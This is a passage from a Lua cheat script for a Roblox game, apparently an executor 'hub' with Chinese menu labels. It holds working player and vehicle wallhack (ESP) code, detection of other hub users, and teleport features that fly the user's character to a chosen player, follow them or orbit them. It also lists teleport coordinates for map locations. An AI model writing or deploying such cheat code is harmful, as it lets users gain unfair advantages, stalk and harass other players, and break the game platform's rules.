            local localRootNow = getRootPart(LocalPlayer.Character)
        local distNow = 0
        if localRootNow then
            distNow = math.floor((localRootNow.Position - targetPos).Magnitude)
        end
        if distNow > 1000 then
            if textContainer then textContainer.Visible = false end
            if highlight then highlight.Enabled = false end
            return
        end

        local screenPos, onScreen = cam:WorldToViewportPoint(targetPos)

        if highlight then
                if curChar and curChar.Parent then
                    if highlight.Adornee ~= curChar then
                        highlight.Adornee = curChar
                    end
                    highlight.Enabled = true
                else
                    highlight.Enabled = false
                end
            end

            if not onScreen then
                if textContainer then textContainer.Visible = false end
                return
            end

            local nameTxt = "ZRL-HUB用户[" .. player.Name .. "]"
        if nameLabel.Text ~= nameTxt then nameLabel.Text = nameTxt end
        local health = getHealth(curChar)
        local infoTxt = string.format("[%d/%d]", distNow, health)
        if infoLabel.Text ~= infoTxt then infoLabel.Text = infoTxt end

            if textContainer then
                textContainer.Visible = true
                local textWidth  = 220
                local textHeight = 38
                textContainer.Position = UDim2.new(
                    0, screenPos.X - textWidth / 2,
                    0, screenPos.Y - textHeight / 2
                )
                textContainer.Size = UDim2.new(0, textWidth, 0, textHeight)
            end
        end

        local tracker = {
            player = player,
            screenGui = screenGui,
            textContainer = textContainer,
            nameLabel = nameLabel,
            infoLabel = infoLabel,
            highlight = highlight,
            heartbeat = (function()
                local tk = 0
                return RunService.Heartbeat:Connect(function()
                    tk = tk + 1
                    if tk % 3 ~= 0 then return end
                    updateDisplay()
                end)
            end)()
        }

        updateDisplay()
        table.insert(espData.trackers, tracker)
        return tracker
    end

    local function removeESP(player)
        for i = #espData.trackers, 1, -1 do
            local tracker = espData.trackers[i]
            if tracker.player == player then
                if tracker.screenGui then tracker.screenGui:Destroy() end
                if tracker.highlight then tracker.highlight:Destroy() end
                if tracker.heartbeat then tracker.heartbeat:Disconnect() end
                table.remove(espData.trackers, i)
            end
        end
    end

    local function hasTracker(player)
        for _, t in pairs(espData.trackers) do
            if t.player == player then return true end
        end
        return false
    end

    local function refreshAllESP()
        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer and table.find(genv.PiScriptUsers, player.UserId) then
                if not hasTracker(player) then
                    createESP(player)
                end
            end
        end
    end

    local function scanAndAddUsers()
        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer then
                local character = player.Character

                if character and character.Parent and isPlayingSecretAnimation(character) then
                    if not table.find(genv.PiScriptUsers, player.UserId) then
                        table.insert(genv.PiScriptUsers, player.UserId)
                    end
                end

                if table.find(genv.PiScriptUsers, player.UserId) then
                    if espEnabled and not hasTracker(player) then
                        createESP(player)
                    end
                end
            end
        end
    end

    local function monitorPlayers()
        for _, player in ipairs(Players:GetPlayers()) do
            if player ~= LocalPlayer then
                local charConn = player.CharacterAdded:Connect(function(character)
                    task.wait(0.5)
                    if table.find(genv.PiScriptUsers, player.UserId) and espEnabled then
                        if not hasTracker(player) then
                            createESP(player)
                        end
                    end
                end)
                table.insert(espData.connections, charConn)

                if player.Character and table.find(genv.PiScriptUsers, player.UserId) then
                    if not hasTracker(player) then
                        createESP(player)
                    end
                end
            end
        end

        local playerConn = Players.PlayerAdded:Connect(function(player)
            if player == LocalPlayer then return end

            local charConn = player.CharacterAdded:Connect(function(character)
                task.wait(0.5)
                if table.find(genv.PiScriptUsers, player.UserId) and espEnabled then
                    if not hasTracker(player) then
                        createESP(player)
                    end
                end
            end)
            table.insert(espData.connections, charConn)

            if player.Character and table.find(genv.PiScriptUsers, player.UserId) then
                if not hasTracker(player) then
                    createESP(player)
                end
            end
        end)
        table.insert(espData.connections, playerConn)

        local leaveConn = Players.PlayerRemoving:Connect(function(player)
            removeESP(player)
        end)
        table.insert(espData.connections, leaveConn)

        local scanAccum = 0
        local scanConn = RunService.Heartbeat:Connect(function(dt)
            if not espEnabled then return end
            scanAccum = scanAccum + dt
            if scanAccum >= config.scanInterval then
                scanAccum = 0
                scanAndAddUsers()
            end
        end)
        table.insert(espData.connections, scanConn)
    end

    _G.PiESPModule = {
        enable = function()
            espEnabled = true
            config.enabled = true
            cleanESP()
            monitorPlayers()
            scanAndAddUsers()
            refreshAllESP()
            task.delay(config.scanInterval, function()
                if espEnabled then scanAndAddUsers() end
            end)
            task.delay(config.scanInterval * 3, function()
                if espEnabled then scanAndAddUsers() end
            end)
        end,
        disable = function()
            espEnabled = false
            config.enabled = false
            cleanESP()
            genv.PiScriptUsers = {}
        end,
        isEnabled = function()
            return espEnabled
        end
    }
end)

run(function()
    local module = _G.PiESPModule

    safe("w",function() return sec_T14:AddToggle{"ZRL-HUB用户透视",false,function(state)
            if state then
                module.enable()
            else
                module.disable()
            end
        end} end)
end)

safe("w",function() return   end)

local run = function(func) func() end

run(function()
    local vehicleESPEnabled = false
    local espData = { trackers = {}, connections = {} }

    local VEHICLE_COLOR = Color3.fromRGB(0, 0, 0)
    local STROKE_COLOR = Color3.fromRGB(255, 255, 255)

    local vehicleElements = {
        name = true,
        distance = true,
        highlight = true,
        box = true,
        tracer = true
    }

    local textPosition = "中间"
    local tracerOrigin = "屏幕底部"

    local function cleanESP()
        for _, tracker in pairs(espData.trackers) do
            if tracker.screenGui then tracker.screenGui:Destroy() end
            if tracker.highlight then tracker.highlight:Destroy() end
            if tracker.box then tracker.box:Remove() end
            if tracker.tracerLine then tracker.tracerLine:Remove() end
            if tracker.update then tracker.update:Disconnect() end
            if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
        end
        for _, conn in pairs(espData.connections) do
            if conn then conn:Disconnect() end
        end
        espData.trackers = {}
        espData.connections = {}
    end

    local function getRootPart(character)
        return character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChildWhichIsA("BasePart"))
    end

    local function getVehiclePos(vehicle)
        if not vehicle then return nil end

        local ap = vehicle:GetAttribute("CharacterPosition") or vehicle:GetAttribute("DelayedCharacterPosition") or vehicle:GetAttribute("Position")
        if ap and typeof(ap) == "Vector3" and ap.Magnitude > 1 then
            return ap
        end

        local part = vehicle.PrimaryPart
            or vehicle:FindFirstChild("HumanoidRootPart")
            or vehicle:FindFirstChildWhichIsA("BasePart")
        if part and part.Position.Magnitude > 1 then
            return part.Position
        end

        local ok, pivot = pcall(function()
            return vehicle:GetPivot()
        end)
        if ok and pivot and pivot.Position.Magnitude > 1 then
            return pivot.Position
        end

        return nil
    end

    local function getVehicleName(vehicle)
        local displayName = vehicle:GetAttribute("DisplayName") or vehicle:GetAttribute("Name")
        if displayName then return displayName end
        return vehicle.Name
    end

    local function createESP(vehicle)
        if not vehicleESPEnabled or not vehicle:IsA("Model") then return end

        for i, tracker in pairs(espData.trackers) do
            if tracker.vehicle == vehicle then
                if tracker.screenGui then tracker.screenGui:Destroy() end
                if tracker.highlight then tracker.highlight:Destroy() end
                if tracker.box then tracker.box:Remove() end
                if tracker.tracerLine then tracker.tracerLine:Remove() end
                if tracker.update then tracker.update:Disconnect() end
                if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                table.remove(espData.trackers, i)
                break
            end
        end

        local targetPos = getVehiclePos(vehicle)
        if not targetPos then return end

        local screenGui = Instance.new("ScreenGui")
        screenGui.Name = "VehicleESP_Text"
        screenGui.ResetOnSpawn = false
        screenGui.IgnoreGuiInset = true
        screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        screenGui.Parent = game.CoreGui

        local textContainer = Instance.new("Frame")
        textContainer.Name = "TextContainer"
        textContainer.BackgroundTransparency = 1
        textContainer.Size = UDim2.new(0, 220, 0, 40)
        textContainer.Position = UDim2.new(0, -9999, 0, -9999)
        textContainer.Visible = false
        textContainer.Parent = screenGui

        local nameLabel = Instance.new("TextLabel")
        nameLabel.Name = "NameLabel"
        nameLabel.Size = UDim2.new(1, 0, 0.5, 0)
        nameLabel.Position = UDim2.new(0, 0, 0, 0)
        nameLabel.BackgroundTransparency = 1
        nameLabel.TextColor3 = VEHICLE_COLOR
        nameLabel.TextSize = 14
        nameLabel.Font = Enum.Font.SourceSansBold
        nameLabel.Text = "[车辆] " .. getVehicleName(vehicle)
        nameLabel.TextYAlignment = Enum.TextYAlignment.Bottom
        nameLabel.TextStrokeTransparency = 0
        nameLabel.TextStrokeColor3 = STROKE_COLOR
        nameLabel.Visible = vehicleElements.name
        nameLabel.Parent = textContainer

        local distLabel = Instance.new("TextLabel")
        distLabel.Name = "DistLabel"
        distLabel.Size = UDim2.new(1, 0, 0.5, 0)
        distLabel.Position = UDim2.new(0, 0, 0.5, 0)
        distLabel.BackgroundTransparency = 1
        distLabel.TextColor3 = VEHICLE_COLOR
        distLabel.TextSize = 12
        distLabel.Font = Enum.Font.SourceSans
        distLabel.TextYAlignment = Enum.TextYAlignment.Top
        distLabel.TextStrokeTransparency = 0
        distLabel.TextStrokeColor3 = STROKE_COLOR
        distLabel.Visible = vehicleElements.distance
        distLabel.Parent = textContainer

        local highlight = Instance.new("Highlight")
        highlight.Name = "VehicleESP_Highlight"
        highlight.Adornee = vehicle
        highlight.Enabled = vehicleElements.highlight
        highlight.FillColor = VEHICLE_COLOR
        highlight.FillTransparency = 0.75
        highlight.OutlineColor = VEHICLE_COLOR
        highlight.OutlineTransparency = 0
        highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
        highlight.Parent = game.CoreGui

        local boxSquare = Drawing.new("Square")
        boxSquare.Thickness = 1
        boxSquare.Color = VEHICLE_COLOR
        boxSquare.Filled = false
        boxSquare.Transparency = 1
        boxSquare.Visible = false

        local tracerLine = Drawing.new("Line")
        tracerLine.Thickness = 1
        tracerLine.Color = VEHICLE_COLOR
        tracerLine.Transparency = 0.5
        tracerLine.Visible = false

        local updateConnection

        local function hideAll()
            if boxSquare then boxSquare.Visible = false end
            if textContainer then textContainer.Visible = false end
            if tracerLine then tracerLine.Visible = false end
        end

        local function updateDisplay()
            if not vehicleESPEnabled or not vehicle.Parent then
                hideAll()
                return
            end

            local cam = workspace.CurrentCamera
            if not cam then hideAll(); return end

            local localPlayer = game.Players.LocalPlayer
            local myChr = localPlayer.Character
            local myRoot = getRootPart(myChr)

            local targetPos = getVehiclePos(vehicle)
            if not targetPos then hideAll(); return end

            local hasPhysicalModel = vehicle.PrimaryPart or vehicle:FindFirstChildWhichIsA("BasePart")
            local screenPos, onScreen = cam:WorldToViewportPoint(targetPos)

            if not onScreen then
                hideAll()
                return
            end

            if nameLabel then
                nameLabel.Text = "[车辆] " .. getVehicleName(vehicle)
                nameLabel.Visible = vehicleElements.name
            end

            if distLabel then
                local dist = (myRoot and targetPos) and (myRoot.Position - targetPos).Magnitude or 0
                distLabel.Text = string.format("[%.1f]", dist)
                distLabel.Visible = vehicleElements.distance
            end

            local boxPosX, boxPosY, boxW, boxH = nil, nil, nil, nil

            if hasPhysicalModel then
                local cf, size = vehicle:GetBoundingBox()
                local corners = {
                    cf * CFrame.new(size.X/2, size.Y/2, size.Z/2), cf * CFrame.new(-size.X/2, size.Y/2, size.Z/2),
                    cf * CFrame.new(size.X/2, size.Y/2, -size.Z/2), cf * CFrame.new(-size.X/2, size.Y/2, -size.Z/2),
                    cf * CFrame.new(size.X/2, -size.Y/2, size.Z/2), cf * CFrame.new(-size.X/2, -size.Y/2, size.Z/2),
                    cf * CFrame.new(size.X/2, -size.Y/2, -size.Z/2), cf * CFrame.new(-size.X/2, -size.Y/2, -size.Z/2)
                }
                local minX, minY, maxX, maxY = math.huge, math.huge, -math.huge, -math.huge
                local onScreenCount = 0
                for _, c in ipairs(corners) do
                    local sPos, onScr = cam:WorldToViewportPoint(c.Position)
                    if onScr then
                        onScreenCount = onScreenCount + 1
                        minX = math.min(minX, sPos.X)
                        maxX = math.max(maxX, sPos.X)
                        minY = math.min(minY, sPos.Y)
                        maxY = math.max(maxY, sPos.Y)
                    end
                end
                if onScreenCount > 0 then
                    boxPosX, boxPosY = minX, minY
                    boxW, boxH = maxX - minX, maxY - minY
                end
            end

            if not boxPosX then
                boxW = 50
                boxH = 50
                boxPosX = screenPos.X - boxW / 2
                boxPosY = screenPos.Y - boxH / 2
            end

            if textContainer then
                textContainer.Visible = true
                local textWidth  = 220
                local textHeight = 38
                local textX = boxPosX + boxW / 2 - textWidth / 2
                local textY
                if textPosition == "上方" then
                    textY = boxPosY - textHeight
                else
                    textY = boxPosY + boxH / 2 - textHeight / 2
                end
                textContainer.Position = UDim2.new(0, textX, 0, textY)
                textContainer.Size = UDim2.new(0, textWidth, 0, textHeight)
            end

            if vehicleElements.tracer and tracerLine then
                tracerLine.Visible = true
                local vp = cam.ViewportSize
                if tracerOrigin == "屏幕中心" then
                    tracerLine.From = Vector2.new(vp.X / 2, vp.Y / 2)
                elseif tracerOrigin == "屏幕顶部" then
                    tracerLine.From = Vector2.new(vp.X / 2, 0)
                else
                    tracerLine.From = Vector2.new(vp.X / 2, vp.Y)
                end
                tracerLine.To = Vector2.new(screenPos.X, screenPos.Y)
            elseif tracerLine then
                tracerLine.Visible = false
            end

            if vehicleElements.box and boxSquare then
                boxSquare.Size     = Vector2.new(boxW, boxH)
                boxSquare.Position = Vector2.new(boxPosX, boxPosY)
                boxSquare.Visible  = true
            elseif boxSquare then
                boxSquare.Visible = false
            end

            if highlight then
                highlight.Enabled = vehicleElements.highlight and (hasPhysicalModel ~= nil)
            end
        end

        local ancestryConn = vehicle.AncestryChanged:Connect(function(_, parent)
            if parent == nil then
                task.wait(0.5)
                for i, tracker in pairs(espData.trackers) do
                    if tracker.vehicle == vehicle then
                        if tracker.screenGui then tracker.screenGui:Destroy() end
                        if tracker.highlight then tracker.highlight:Destroy() end
                        if tracker.box then tracker.box:Remove() end
                        if tracker.tracerLine then tracker.tracerLine:Remove() end
                        if tracker.update then tracker.update:Disconnect() end
                        if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                        table.remove(espData.trackers, i)
                        break
                    end
                end
            end
        end)

        updateConnection = game:GetService("RunService").Heartbeat:Connect(updateDisplay)
        local tracker = {
            vehicle = vehicle,
            screenGui = screenGui,
            nameLabel = nameLabel,
            distLabel = distLabel,
            box = boxSquare,
            tracerLine = tracerLine,
            highlight = highlight,
            update = updateConnection,
            ancestryConnection = ancestryConn
        }
        updateDisplay()
        table.insert(espData.trackers, tracker)
        return tracker
    end

    local function refreshAllESP()
        local gameplay = workspace:FindFirstChild("Gameplay")
        if not gameplay then return end
        local vehicles = gameplay:FindFirstChild("Vehicles")
        if not vehicles then return end

        for _, vehicle in ipairs(vehicles:GetChildren()) do
            if vehicle:IsA("Model") then
                local hasESP = false
                for _, tracker in pairs(espData.trackers) do
                    if tracker.vehicle == vehicle then hasESP = true; break end
                end
                if not hasESP then createESP(vehicle) end
            end
        end
    end

    local function startPeriodicCheck()
        local checkConn = game:GetService("RunService").Heartbeat:Connect(function()
            if not vehicleESPEnabled then return end
            refreshAllESP()
        end)
        table.insert(espData.connections, checkConn)
    end

    local function monitorVehicles()
        local gameplay = workspace:FindFirstChild("Gameplay")
        if not gameplay then return end
        local vehicles = gameplay:FindFirstChild("Vehicles")
        if not vehicles then return end

        refreshAllESP()
        startPeriodicCheck()

        local addConn = vehicles.ChildAdded:Connect(function(child)
            if vehicleESPEnabled and child:IsA("Model") then
                task.wait(0.5)
                createESP(child)
            end
        end)
        table.insert(espData.connections, addConn)
    end

    safe("w",function() return sec_T14:AddToggle{"车辆透视总开关",false,function(Value)
            vehicleESPEnabled = Value
            if Value then
                cleanESP()
                monitorVehicles()
            else
                cleanESP()
            end
        end} end)

    safe("w",function() return sec_T14:AddToggle{"显示车辆名称",false,function(Value)
            vehicleElements.name = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.nameLabel then tracker.nameLabel.Visible = Value end
            end
    end} end)

    safe("w",function() return sec_T14:AddToggle{"显示车辆距离",false,function(Value)
            vehicleElements.distance = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.distLabel then tracker.distLabel.Visible = Value end
            end
    end} end)

    safe("w",function() return sec_T14:AddToggle{"显示车辆高亮",false,function(Value)
            vehicleElements.highlight = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.highlight then tracker.highlight.Enabled = Value and tracker.vehicle ~= nil end
            end
    end} end)

    safe("w",function() return sec_T14:AddToggle{"显示车辆方框",false,function(Value)
            vehicleElements.box = Value
            for _, tracker in pairs(espData.trackers) do
                if tracker.box then tracker.box.Visible = Value end
            end
    end} end)

    safe("w",function() return sec_T14:AddToggle{"显示车辆追踪线",false,function(Value)
            vehicleElements.tracer = Value
            for _, tracker in pairs(espData.trackers) do
                if not Value and tracker.tracerLine then tracker.tracerLine.Visible = false end
            end
    end} end)

    safe("w",function() return sec_T14:AddDropdown{Name="车辆名称显示位置",Options={"上方", "中间"},Default="中间",Multi=false,Callback=function(Value) textPosition = Value end} end)

    safe("w",function() return sec_T14:AddDropdown{Name="追踪线起点",Options={"屏幕底部", "屏幕中心", "屏幕顶部"},Default="屏幕底部",Multi=false,Callback=function(Value) tracerOrigin = Value end} end)
end)

safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
end
do
    local tab_T15 = safe("tab",function() return Window:AddTab{"传送","grid"} end)
    local sec_T15 = tab_T15 and safe("sec",function() return tab_T15:AddSection("传送") end)
    local TT = sec_T15 or ({})
local run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end

        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end

            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude

            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end

            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)

            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps

            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local Workspace   = game:GetService("Workspace")
    local LocalPlayer = Players.LocalPlayer

    local playerDropdown = nil

    local tpDirection = "后面"
    local tpDistance  = 2

    local followConfig = {
        enabled    = false,
        targetName = nil,
        connection = nil,
    }

    local spectateConfig = {
        enabled    = false,
        targetName = nil,
        connection = nil,
        charConn   = nil,
        lastCF     = nil,
    }

    local orbitConfig = {
        enabled    = false,
        targetName = nil,
        connection = nil,
        speedInput = 10,
        direction  = "顺时针",
        angle      = 0,
    }

    local function getTargetCF(p)
        if not p then return nil end
        local ch = p.Character
        if ch then
            local hrp = ch:FindFirstChild("HumanoidRootPart")
            if hrp and hrp.Position.Magnitude > 1 then
                return hrp.CFrame
            end
            local part = ch:FindFirstChild("UpperTorso")
                or ch:FindFirstChild("Torso")
                or ch:FindFirstChild("Head")
            if part and part.Position.Magnitude > 1 then
                return part.CFrame
            end
            local ok, pivot = pcall(function() return ch:GetPivot() end)
            if ok and pivot and pivot.Position.Magnitude > 1 then
                return pivot
            end
        end
        local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
        if ap and typeof(ap) == "Vector3" and ap.Magnitude > 1 then
            return CFrame.new(ap)
        end
        return spectateConfig.lastCF
    end

    local function getPlrPosAndCF(p)
        local cf = getTargetCF(p)
        if not cf then return nil, nil end
        return cf.Position, cf
    end

    local function getRelativePos(p, direction, dist)
        direction = direction or tpDirection
        dist      = dist or tpDistance
        local pos, cf = getPlrPosAndCF(p)
        if not pos then return nil end
        if not cf then
            return pos + Vector3.new(0, 3, 0)
        end

        local offset
        if direction == "前面" then
            offset = cf.LookVector * dist
        elseif direction == "后面" then
            offset = -cf.LookVector * dist
        elseif direction == "左边" then
            offset = -cf.RightVector * dist
        elseif direction == "右边" then
            offset = cf.RightVector * dist
        else
            offset = -cf.LookVector * dist
        end

        return pos + offset + Vector3.new(0, 1, 0)
    end

    local function stopFollow()
        followConfig.enabled = false
        if followConfig.connection then
            followConfig.connection:Disconnect()
            followConfig.connection = nil
        end
        if _G.StopFly then
            pcall(_G.StopFly)
        end
    end

    local function startFollow(targetName)
        stopFollow()
        if not targetName or targetName == "无" then return end
        local target = Players:FindFirstChild(targetName)
        if not target then return end

        followConfig.enabled = true
        followConfig.targetName = targetName

        followConfig.connection = RunService.Heartbeat:Connect(function()
            if not followConfig.enabled then return end
            if not target or not target.Parent then
                stopFollow()
                return
            end

            local char = LocalPlayer.Character
            local hrp  = char and char:FindFirstChild("HumanoidRootPart")
            local hum  = char and char:FindFirstChildOfClass("Humanoid")
            if not hrp or not hum then return end

            local relPos = getRelativePos(target)
            if not relPos then return end

            hum.PlatformStand = true
            local lookCF = CFrame.new(relPos) * hrp.CFrame.Rotation
            hrp.CFrame = lookCF
            hrp.Velocity = Vector3.zero
        end)
    end

    local function stopSpectate()
        spectateConfig.enabled = false
        spectateConfig.targetName = nil
        spectateConfig.lastCF = nil
        if spectateConfig.connection then
            spectateConfig.connection:Disconnect()
            spectateConfig.connection = nil
        end
        if spectateConfig.charConn then
            spectateConfig.charConn:Disconnect()
            spectateConfig.charConn = nil
        end
        local camera = Workspace.CurrentCamera
        if camera then

            camera.CameraType = Enum.CameraType.Custom
            local char = LocalPlayer.Character
            local hum  = char and char:FindFirstChildOfClass("Humanoid")
            if hum then
                camera.CameraSubject = hum
            end
        end
    end

    local function startSpectate(targetName)
        stopSpectate()
        if not targetName or targetName == "无" then return end
        local target = Players:FindFirstChild(targetName)
        if not target then return end

        local camera = Workspace.CurrentCamera
        if not camera then return end

        spectateConfig.enabled = true
        spectateConfig.targetName = targetName
        spectateConfig.lastCF = getTargetCF(target)

        local function applySubject()
            local ch = target.Character
            local hum = ch and ch:FindFirstChildOfClass("Humanoid")
            if hum then
                camera.CameraType = Enum.CameraType.Custom
                camera.CameraSubject = hum
            end
        end
        applySubject()

        spectateConfig.charConn = target.CharacterAdded:Connect(function()
            spectateConfig.lastCF = nil
            task.wait(0.5)
            if spectateConfig.enabled and spectateConfig.targetName == target.Name then
                applySubject()
            end
        end)

        spectateConfig.connection = RunService.RenderStepped:Connect(function()
            if not spectateConfig.enabled then return end
            if not target or not target.Parent then
                stopSpectate()
                return
            end

            local ch = target.Character
            local hum = ch and ch:FindFirstChildOfClass("Humanoid")
            if hum then

                if camera.CameraSubject ~= hum then
                    camera.CameraType = Enum.CameraType.Custom
                    camera.CameraSubject = hum
                end
            else

                local ap = target:GetAttribute("CharacterPosition")
                    or target:GetAttribute("DelayedCharacterPosition")
                if ap and typeof(ap) == "Vector3" and ap.Magnitude > 1 then
                    local camCF = camera.CFrame

                    camera.CFrame = CFrame.new(ap + Vector3.new(0, 5, 0)) * camCF.Rotation
                end
            end
        end)
    end

    local function stopOrbit()
        orbitConfig.enabled = false
        orbitConfig.targetName = nil
        if orbitConfig.connection then
            orbitConfig.connection:Disconnect()
            orbitConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startOrbit(targetName)
        stopOrbit()
        if not targetName or targetName == "无" then return end
        local target = Players:FindFirstChild(targetName)
        if not target then return end

        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        orbitConfig.enabled = true
        orbitConfig.targetName = targetName
        orbitConfig.angle = 0

        orbitConfig.connection = RunService.Heartbeat:Connect(function(dt)
            if not orbitConfig.enabled then return end
            if not target or not target.Parent then
                stopOrbit()
                return
            end

            local baseCF = getTargetCF(target)
            if not baseCF then return end

            local degPerSec = orbitConfig.speedInput * 10
            local dirSign = (orbitConfig.direction == "逆时针") and -1 or 1
            orbitConfig.angle = orbitConfig.angle + math.rad(degPerSec) * dt * dirSign

            local r = tpDistance
            local ox = math.cos(orbitConfig.angle) * r
            local oz = math.sin(orbitConfig.angle) * r

            local orbitPos = baseCF.Position + Vector3.new(ox, 1, oz)

            local lookCF = CFrame.lookAt(orbitPos, baseCF.Position)
            hum.PlatformStand = true
            hrp.CFrame = lookCF
            hrp.Velocity = Vector3.zero
        end)
    end

    local function RefreshPlayerList()
        if playerDropdown then
            pcall(function()
                if playerDropdown.Remove then playerDropdown:Remove()
                elseif playerDropdown.Destroy then playerDropdown:Destroy() end
            end)
            playerDropdown = nil
        end

        local newNames = {"无"}
        for _, p in ipairs(plrs:GetPlayers()) do
            if p ~= lp then table.insert(newNames, p.Name) end
        end

        if C.tpTarget and C.tpTarget ~= "无" then
            local found = false
            for _, name in ipairs(newNames) do
                if name == C.tpTarget then
                    found = true
                    break
                end
            end
            if not found then C.tpTarget = "无" end
        end

        safe("w",function() return sec_T15:AddDropdown{Name="选择传送玩家",Options=newNames,Default=C.tpTarget,Multi=false,Callback=function(name) C.tpTarget = name end} end)
    end

    RefreshPlayerList()

    safe("w",function() return sec_T15:AddDropdown{Name="传送方向",Options={"前面", "后面", "左边", "右边"},Default="后面",Multi=false,Callback=function(v) tpDirection = v end} end)

    safe("w",function() return sec_T15:AddInput{"传送距离","输入","3",function(input)
            local n = tonumber(input)
            if n and n >= 0 then tpDistance = n end
        end} end)

    safe("w",function() return sec_T15:AddButton{"传送到选定玩家","",function()
            if not C.tpTarget or C.tpTarget == "无" then return end
            local target = plrs:FindFirstChild(C.tpTarget)
            if not target then return end
            local relPos = getRelativePos(target)
            if not relPos then return end
            _G.FlyTo(relPos)
        end} end)

    safe("w",function() return sec_T15:AddToggle{"持续传送",false,function(state)
            if state then
                if not C.tpTarget or C.tpTarget == "无" then return end
                startFollow(C.tpTarget)
            else
                stopFollow()
            end
        end} end)

    safe("w",function() return sec_T15:AddToggle{"查看选定玩家",false,function(state)
            if state then
                if not C.tpTarget or C.tpTarget == "无" then return end
                startSpectate(C.tpTarget)
            else
                stopSpectate()
            end
        end} end)

    safe("w",function() return sec_T15:AddToggle{"环绕玩家",false,function(state)
            if state then
                if not C.tpTarget or C.tpTarget == "无" then return end
                startOrbit(C.tpTarget)
            else
                stopOrbit()
            end
        end} end)

    safe("w",function() return sec_T15:AddDropdown{Name="环绕方向",Options={"顺时针", "逆时针"},Default="顺时针",Multi=false,Callback=function(v) orbitConfig.direction = v end} end)

    safe("w",function() return sec_T15:AddInput{"环绕速度","输入","10",function(input)
            local n = tonumber(input)
            if n and n > 0 then
                orbitConfig.speedInput = n
            end
        end} end)

    safe("w",function() return sec_T15:AddButton{"刷新玩家列表","",RefreshPlayerList} end)
    safe("w",function() return   end)
end)

run(function()
    local teleportData = {
        {n = "车辆经销商", p = Vector3.new(3719.9501953125, 3.018573522567749, -333.3118591308594), region = "圣奥里"},
        {n = "医院", p = Vector3.new(3980.091064453125, 2.876060724258423, -138.79454040527344), region = "圣奥里"},
        {n = "警察局", p = Vector3.new(3364.273193359375, 3.9188079834, -394.7233581542969), region = "圣奥里"},
        {n = "圣奥里修车店", p = Vector3.new(2782.46875, 2.630995750427246, -418.59930419921875), region = "圣奥里"},
        {n = "圣奥里银行", p = Vector3.new(3134.05419921875, 6.116048336029053, -171.36976623535156), region = "圣奥里"},
        {n = "圣奥里服装店", p = Vector3.new(3617.91259765625, 3.1072206497192383, -452.8206481933594), region = "圣奥里"},
        {n = "圣奥里平民重生", p = Vector3.new(3741.114990234375, 3.720573663711548, -438.1059875488281), region = "圣奥里"},
        {n = "圣奥里码头", p = Vector3.new(4527.65625, -23.968238830566406, -280.59356689453125), region = "圣奥里"},
        {n = "圣奥里餐饮店", p = Vector3.new(3182.416748046875, 3.01859188079834, 426.5179138183594), region = "圣奥里"},
        {n = "消防部门", p = Vector3.new(3578.676025390625, 8.408823013305664, 579.6567993164062), region = "圣奥里"},
        {n = "宠物店", p = Vector3.new(3678.237305, 3.017920, 693.114624), region = "圣奥里"},
        {n = "圣奥里大码头", p = Vector3.new(2736.307617, 2.630299, -1120.333008), region = "圣奥里"},
        {n = "圣奥里海滩桥下(消星点)", p = Vector3.new(3964.504395, -25.068211, -854.057251), region = "圣奥里"},
        {n = "大景超级超市", p = Vector3.new(3936.582764, 3.038293, 1136.326416), region = "大景"},
        {n = "转运中心", p = Vector3.new(4152.919922, 2.631675, 941.446045), region = "大景"},
        {n = "道路服务", p = Vector3.new(4271.332520, 2.628108, 1200.086914), region = "大景"},
        {n = "大景餐饮店", p = Vector3.new(4476.997559, 3.037825, 906.802979), region = "大景"},
